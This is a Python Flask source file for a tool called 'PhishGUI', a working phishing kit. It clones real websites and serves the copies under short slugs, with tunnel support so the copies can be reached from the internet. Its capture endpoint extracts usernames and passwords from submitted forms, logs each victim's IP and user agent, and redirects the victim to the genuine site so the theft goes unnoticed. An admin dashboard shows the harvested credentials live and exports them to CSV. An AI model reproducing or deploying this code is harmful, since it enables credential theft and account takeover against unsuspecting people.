#!/usr/bin/env python3
import argparse
import csv
import io
import json
import os
import re
import secrets
import sys
import threading
import time

from flask import (Flask, Response, abort, jsonify, redirect, render_template,
                   request, session, url_for)
from jinja2 import ChoiceLoader, FileSystemLoader
from werkzeug.middleware.proxy_fix import ProxyFix

from core import db, fetcher, net, tunnel

ROOT = os.path.dirname(os.path.abspath(__file__))
CONFIG_PATH = os.path.join(ROOT, "config.json")
RESERVED = {"admin", "static", "favicon.ico", "__capture", "api"}

cfg = json.load(open(CONFIG_PATH)) if os.path.exists(CONFIG_PATH) else {}
cfg.setdefault("bind_mode", "lan")
cfg.setdefault("bind_custom", "127.0.0.1")
cfg.setdefault("ngrok_authtoken", "")
cfg.setdefault("tunnel_autostart", False)


def save_cfg():
    with open(CONFIG_PATH, "w") as fh:
        json.dump(cfg, fh, indent=2)


app = Flask(__name__, template_folder="templates", static_folder="static")
app.jinja_env.loader = ChoiceLoader([
    FileSystemLoader(os.path.join(ROOT, "templates")),
    FileSystemLoader(os.path.join(ROOT, "admin")),
])
app.secret_key = cfg.get("secret_key") or secrets.token_hex(32)
app.wsgi_app = ProxyFix(app.wsgi_app, x_for=1, x_proto=1, x_host=1)

BOOT_TS = int(time.time())
TUNNEL = tunnel.TunnelManager()
TUNNEL.on_url = lambda u: (cfg.__setitem__("public_url", u), save_cfg())


def port():
    return int(cfg.get("port", 8080))


def bind_host():
    return net.resolve_bind(cfg.get("bind_mode", "lan"), cfg.get("bind_custom", ""))


def client_ip():
    return (request.headers.get("CF-Connecting-IP")
            or request.headers.get("X-Forwarded-For", "").split(",")[0].strip()
            or request.remote_addr or "")


def redirect_target(site):
    mode = cfg.get("redirect_mode", "real")
    if mode == "custom":
        return cfg.get("custom_redirect") or site["url"]
    if mode == "none":
        return ""
    return site["url"]


def brand(site):
    """Normalised (bg, ink, accent) so any stored colour stays readable."""
    raw = (site["color"] or "").strip()
    m = re.fullmatch(r"#?([0-9a-fA-F]{3}|[0-9a-fA-F]{6})", raw)
    if m:
        h = m.group(1)
        if len(h) == 3:
            h = "".join(ch * 2 for ch in h)
    else:
        h = "2563eb"
    r, g, b = int(h[0:2], 16), int(h[2:4], 16), int(h[4:6], 16)
    lum = 0.299 * r + 0.587 * g + 0.114 * b
    bg = "#" + h
    return bg, ("#0b0f16" if lum > 150 else "#ffffff"), (bg if lum > 70 else "#93c5fd")


# ----------------------------------------------------------------- auth
def admin_required(fn):
    from functools import wraps

    @wraps(fn)
    def wrapper(*a, **kw):
        if not session.get("adm"):
            return redirect(url_for("admin_login"))
        return fn(*a, **kw)
    return wrapper


@app.after_request
def no_store(resp):
    if request.path.startswith("/admin"):
        resp.headers["Cache-Control"] = "no-store"
        resp.headers["X-Robots-Tag"] = "noindex"
    return resp


@app.route("/admin/login", methods=["GET", "POST"])
def admin_login():
    error = None
    if request.method == "POST":
        if (request.form.get("u") == cfg.get("admin_user")
                and request.form.get("p") == cfg.get("admin_pass")):
            session["adm"] = True
            return redirect(url_for("admin"))
        error = "Invalid credentials"
    return render_template("login.html", error=error)


@app.route("/admin/logout")
def admin_logout():
    session.clear()
    return redirect(url_for("admin_login"))


# ----------------------------------------------------------------- public
@app.route("/")
def index():
    sites = db.all_sites(only_enabled=True)
    return render_template("index.html", sites=sites, host=request.url_root.rstrip("/"))


@app.route("/favicon.ico")
def favicon():
    return Response(status=204)


@app.route("/<slug>")
@app.route("/<slug>/<path:sub>")
def clone(slug, sub=""):
    if slug in RESERVED:
        abort(404)
    site = db.site_by_slug(slug)
    if not site or not site["enabled"]:
        abort(404)

    sid = request.cookies.get("pg_sid") or secrets.token_hex(8)
    db.touch_visit(sid, site["id"], client_ip(),
                   request.headers.get("User-Agent", ""),
                   request.headers.get("Referer", ""), request.path)
    db.bump_views(site["id"])

    if not fetcher.has_snapshot(slug):
        try:
            fetcher.build_snapshot(slug, site["url"])
            db.mark_snapshot(site["id"], site["url"])
        except Exception:
            b, i, a = brand(site)
            resp = Response(render_template("fallback.html", site=site,
                                            target=redirect_target(site),
                                            bg=b, ink=i, accent=a), mimetype="text/html")
            resp.set_cookie("pg_sid", sid, max_age=86400)
            return resp

    html = fetcher.read_snapshot(slug)
    html = html.replace("__EP__", request.url_root.rstrip("/") + "/__capture/" + slug)
    html = html.replace("__REDIRECT__", redirect_target(site))

    resp = Response(html, mimetype="text/html")
    resp.headers["Cache-Control"] = "no-store"
    resp.set_cookie("pg_sid", sid, max_age=86400)
    return resp


PASS_KEYS = re.compile(r"pass|pwd|passwd|secret", re.I)
USER_KEYS = re.compile(r"email|user|login|ident|account|phone|mobile|handle|nick", re.I)


def pick(form, pattern):
    for k, v in form.items():
        if pattern.search(k) and v:
            return v
    return None


@app.route("/__capture/<slug>", methods=["POST", "GET"])
def capture(slug):
    site = db.site_by_slug(slug)
    if not site:
        abort(404)

    form = {k: v for k, v in request.form.items() if v}
    username, password = pick(form, USER_KEYS), pick(form, PASS_KEYS)
    if not username and not password:
        return redirect(redirect_target(site) or "/")

    sid = request.cookies.get("pg_sid", "")
    extra = {k: v for k, v in form.items() if k != "__page"}
    if not db.recent_dupe(site["id"], username or "", password or ""):
        db.add_cred(site["id"], sid, username or "", password or "", extra,
                    form.get("__page", ""), client_ip(),
                    request.headers.get("User-Agent", ""))
        db.mark_captured(sid, site["id"])

    target = redirect_target(site)
    if target:
        return redirect(target)
    b, i, a = brand(site)
    return render_template("fallback.html", site=site, target="", done=True,
                           bg=b, ink=i, accent=a)


# ----------------------------------------------------------------- admin
@app.route("/admin")
@admin_required
def admin():
    return render_template("dashboard.html", cfg=cfg)


def hosting_state():
    p = port()
    return {
        "bind_mode": cfg.get("bind_mode", "lan"),
        "bind_custom": cfg.get("bind_custom", ""),
        "bind_host": bind_host(),
        "port": p,
        "uptime": int(time.time()) - BOOT_TS,
        "lan_url": f"http://{net.lan_ip()}:{p}",
        "local_url": f"http://127.0.0.1:{p}",
        "tunnel": TUNNEL.status(),
        "ngrok_token_set": bool(cfg.get("ngrok_authtoken")),
        "autostart": bool(cfg.get("tunnel_autostart")),
        "binaries": {
            "cloudflared": bool(tunnel.find_binary("cloudflared")),
            "ngrok": bool(tunnel.find_binary("ngrok")),
        },
    }


@app.route("/admin/api/live")
@admin_required
def api_live():
    window = int(cfg.get("active_window", 60))
    counts = db.active_counts(window)
    sites = [{
        "id": s["id"], "slug": s["slug"], "name": s["name"], "color": s["color"],
        "category": s["category"], "enabled": s["enabled"],
        "views": s["views"], "hits": s["hits"], "active": counts.get(s["id"], 0),
        "snapshot_age": fetcher.snapshot_age(s["slug"]), "url": s["url"],
    } for s in db.all_sites()]

    return jsonify({
        "totals": db.totals(),
        "active_total": sum(counts.values()),
        "sites": sites,
        "creds": [dict(r) for r in db.creds(60)],
        "visits": [dict(r) for r in db.active_visits(window)],
        "public_url": cfg.get("public_url", ""),
        "host": request.url_root.rstrip("/"),
        "redirect_mode": cfg.get("redirect_mode", "real"),
        "custom_redirect": cfg.get("custom_redirect", ""),
        "active_window": window,
        "hosting": hosting_state(),
    })


@app.route("/admin/api/status")
@admin_required
def api_status():
    return jsonify(hosting_state())


@app.route("/admin/api/site/<int:sid>/toggle", methods=["POST"])
@admin_required
def api_toggle(sid):
    db.toggle_site(sid)
    return jsonify(ok=True)


@app.route("/admin/api/site/<int:sid>/refresh", methods=["POST"])
@admin_required
def api_refresh(sid):
    site = db.site_by_id(sid)
    if not site:
        abort(404)
    try:
        final = fetcher.build_snapshot(site["slug"], site["url"])
        db.mark_snapshot(sid, final)
        return jsonify(ok=True, final=final)
    except Exception as e:
        return jsonify(ok=False, error=str(e)), 502


@app.route("/admin/api/site/<int:sid>/delete", methods=["POST"])
@admin_required
def api_delete(sid):
    site = db.site_by_id(sid)
    if site:
        db.delete_site(sid)
        p = fetcher.snapshot_path(site["slug"])
        if os.path.exists(p):
            os.remove(p)
    return jsonify(ok=True)


@app.route("/admin/api/site/add", methods=["POST"])
@admin_required
def api_add():
    data = request.get_json(force=True, silent=True) or {}
    url, name = (data.get("url") or "").strip(), (data.get("name") or "").strip()
    if not url.startswith("http"):
        return jsonify(ok=False, error="URL must start with http(s)://"), 400
    slug = re.sub(r"[^a-z0-9]+", "-", (data.get("slug") or name or url).lower()).strip("-")[:40]
    slug = slug or secrets.token_hex(4)
    if db.site_by_slug(slug):
        return jsonify(ok=False, error="slug exists"), 409
    host = re.sub(r"^https?://", "", url).split("/")[0]
    db.add_site(slug, name or host, url, data.get("category", "custom"),
                data.get("color", "#2563eb"), host)
    return jsonify(ok=True, slug=slug)


@app.route("/admin/api/refresh-all", methods=["POST"])
@admin_required
def api_refresh_all():
    def worker():
        for s in db.all_sites(only_enabled=True):
            try:
                db.mark_snapshot(s["id"], fetcher.build_snapshot(s["slug"], s["url"]))
            except Exception:
                pass
            time.sleep(0.7)
    threading.Thread(target=worker, daemon=True).start()
    return jsonify(ok=True)


@app.route("/admin/api/settings", methods=["POST"])
@admin_required
def api_settings():
    data = request.get_json(force=True, silent=True) or {}
    for key in ("redirect_mode", "custom_redirect", "active_window"):
        if key in data:
            cfg[key] = data[key]
    if data.get("admin_pass"):
        cfg["admin_pass"] = data["admin_pass"]
    if "autostart" in data:
        cfg["tunnel_autostart"] = bool(data["autostart"])
    save_cfg()
    return jsonify(ok=True)


# --------------- hosting control ---------------
@app.route("/admin/api/host", methods=["POST"])
@admin_required
def api_host():
    data = request.get_json(force=True, silent=True) or {}
    mode = data.get("mode")
    if mode not in ("lan", "localhost", "custom"):
        return jsonify(ok=False, error="bad mode"), 400
    if mode == "custom" and not data.get("custom"):
        return jsonify(ok=False, error="custom host required"), 400
    try:
        new_port = int(data.get("port") or port())
    except (TypeError, ValueError):
        return jsonify(ok=False, error="bad port"), 400
    if not (1 <= new_port <= 65535):
        return jsonify(ok=False, error="port out of range"), 400

    cfg["bind_mode"] = mode
    cfg["bind_custom"] = data.get("custom", cfg.get("bind_custom", ""))
    cfg["port"] = new_port
    save_cfg()
    threading.Timer(1.0, restart_self).start()
    return jsonify(ok=True, restarting=True)


@app.route("/admin/api/restart", methods=["POST"])
@admin_required
def api_restart():
    threading.Timer(1.0, restart_self).start()
    return jsonify(ok=True)


def restart_self():
    TUNNEL.stop()
    os.execv(sys.executable, [sys.executable, os.path.abspath(__file__)])


# --------------- tunnel control ---------------
@app.route("/admin/api/tunnel", methods=["POST"])
@admin_required
def api_tunnel():
    data = request.get_json(force=True, silent=True) or {}
    kind = data.get("kind", "none")

    if data.get("token"):
        cfg["ngrok_authtoken"] = data["token"].strip()
        save_cfg()

    if kind == "none":
        TUNNEL.stop()
        cfg["tunnel"] = "none"
        cfg["public_url"] = ""
        save_cfg()
        return jsonify(ok=True, url="")

    if kind == "ngrok" and not cfg.get("ngrok_authtoken"):
        return jsonify(ok=False, error="ngrok authtoken required"), 400

    cfg["tunnel"] = kind
    save_cfg()
    threading.Thread(target=lambda: TUNNEL.start(kind, port(),
                                                cfg.get("ngrok_authtoken", "")),
                     daemon=True).start()

    for _ in range(90):
        st = TUNNEL.status()
        if st["url"] or st["state"] in ("error", "gave up"):
            break
        time.sleep(0.5)
    st = TUNNEL.status()
    return jsonify(ok=bool(st["url"]), url=st["url"], state=st["state"], error=st["error"])


@app.route("/admin/api/tunnel/stop", methods=["POST"])
@admin_required
def api_tunnel_stop():
    TUNNEL.stop()
    cfg["tunnel"] = "none"
    cfg["public_url"] = ""
    save_cfg()
    return jsonify(ok=True)


@app.route("/admin/export.csv")
@admin_required
def export_csv():
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["site", "username", "password", "ip", "page", "created"])
    for r in db.creds(limit=100000):
        w.writerow([r["name"], r["username"], r["password"], r["ip"], r["page"],
                    time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(r["created"]))])
    return Response(buf.getvalue(), mimetype="text/csv",
                    headers={"Content-Disposition": "attachment; filename=creds.csv"})


# ----------------------------------------------------------------- boot
def autosync_loop():
    hours = float(cfg.get("auto_refresh_hours") or 24)
    while True:
        time.sleep(hours * 3600)
        for s in db.all_sites(only_enabled=True):
            age = fetcher.snapshot_age(s["slug"])
            if age is None or age > hours * 3600:
                try:
                    db.mark_snapshot(s["id"], fetcher.build_snapshot(s["slug"], s["url"]))
                except Exception:
                    pass


def main():
    ap = argparse.ArgumentParser(description="PhishGUI")
    ap.add_argument("--init", action="store_true")
    ap.add_argument("--no-fetch", action="store_true")
    ap.add_argument("--port", type=int)
    ap.add_argument("--host", help="explicit bind address")
    ap.add_argument("--lan", action="store_true", help="bind 0.0.0.0 (default)")
    ap.add_argument("--localhost", action="store_true", help="bind 127.0.0.1 only")
    ap.add_argument("--tunnel", choices=["none", "cloudflared", "ngrok", "localhost.run", "serveo"])
    args = ap.parse_args()

    if args.port:
        cfg["port"] = args.port
    if args.host:
        cfg["bind_mode"], cfg["bind_custom"] = "custom", args.host
    elif args.localhost:
        cfg["bind_mode"] = "localhost"
    elif args.lan:
        cfg["bind_mode"] = "lan"
    save_cfg()

    for f in ("templates/index.html", "templates/fallback.html",
              "admin/login.html", "admin/dashboard.html"):
        if not os.path.exists(os.path.join(ROOT, f)):
            sys.exit(f"[!] missing template: {f}")

    db.init()

    if args.init:
        print("[*] seeding database")
        if not args.no_fetch:
            print("[*] fetching live templates")
            for s in db.all_sites(only_enabled=True):
                try:
                    db.mark_snapshot(s["id"], fetcher.build_snapshot(s["slug"], s["url"]))
                    print(f"    ok  {s['slug']}")
                except Exception as e:
                    print(f"    --  {s['slug']}: {e}")
                time.sleep(0.5)
        print("[+] done")
        return

    if args.tunnel and args.tunnel != "none":
        cfg["tunnel"] = args.tunnel
        save_cfg()
        threading.Thread(target=lambda: TUNNEL.start(args.tunnel, port(),
                                                    cfg.get("ngrok_authtoken", "")),
                         daemon=True).start()
    elif cfg.get("tunnel_autostart") and cfg.get("tunnel") not in (None, "none"):
        threading.Thread(target=lambda: TUNNEL.start(cfg["tunnel"], port(),
                                                    cfg.get("ngrok_authtoken", "")),
                         daemon=True).start()

    threading.Thread(target=autosync_loop, daemon=True).start()

    h, p = bind_host(), port()
    print(f"[*] bind       {h}:{p}")
    for u in net.reachable_urls(p):
        print(f"[*] reachable  {u}")
    print(f"[*] panel      http://127.0.0.1:{p}/admin")

    try:
        app.run(host=h, port=p, threaded=True)
    finally:
        TUNNEL.stop()


if __name__ == "__main__":
    main()